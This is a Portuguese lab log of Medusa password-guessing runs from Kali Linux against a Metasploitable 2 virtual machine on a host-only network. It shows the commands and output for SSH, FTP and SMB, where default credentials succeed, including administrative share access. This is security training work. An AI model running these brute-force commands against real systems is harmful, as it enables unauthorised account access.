# Comandos e Logs — Medusa (`192.168.56.101`)

Execuções realizadas no Kali Linux contra o Metasploitable 2 em rede **Host-Only** (`-t 1` para controle de taxa).

## 1. SSH (`-M ssh`)

* **Falha controlada (senha inválida):**
  `medusa -h 192.168.56.101 -u msfadmin -p S123456n -M ssh -t 1`
  `2026-12-19 09:41:54 ACCOUNT CHECK: [ssh] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (1 of 1, 0 complete) Password: S123456n (1 of 1 complete)`

* **Credencial válida:**
  `medusa -h 192.168.56.101 -u msfadmin -p msfadmin -M ssh -t 1`
  `2026-12-19 09:42:33 ACCOUNT CHECK: [ssh] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (1 of 1, 0 complete) Password: msfadmin (1 of 1 complete)`
  `2026-12-19 09:42:33 ACCOUNT FOUND: [ssh] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]`

* **Evidência:** `../images/ssh-teste.png`

## 2. FTP (`-M ftp`)

* **Credencial válida:**
  `medusa -h 192.168.56.101 -u msfadmin -p msfadmin -M ftp -t 1`
  `2026-12-19 09:50:51 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (1 of 1, 0 complete) Password: msfadmin (1 of 1 complete)`
  `2026-12-19 09:50:51 ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]`

* **Evidência:** `../images/ftp-teste.png`

## 3. SMB (`-M smbnt`)

* **Credencial válida:**
  `medusa -h 192.168.56.101 -u msfadmin -p msfadmin -M smbnt -t 1`
  `2026-12-19 09:51:49 ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (1 of 1, 0 complete) Password: msfadmin (1 of 1 complete)`
  `2026-12-19 09:51:49 ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]`

* **Observação com *process substitution* (`<(...)`):**
  `medusa -h 192.168.56.101 -U <(printf "admin\nmsfadmin\n") -P <(printf "123456\nmsfadmin\n") -M smbnt -t 2`
  `FATAL: Failed to create root login thread pool for host: 192.168.56.101`
  > Nota: O Medusa não aceitou o descritor temporário gerado pelo shell como arquivo de entrada nesse cenário, encerrando com falha de pool de threads.
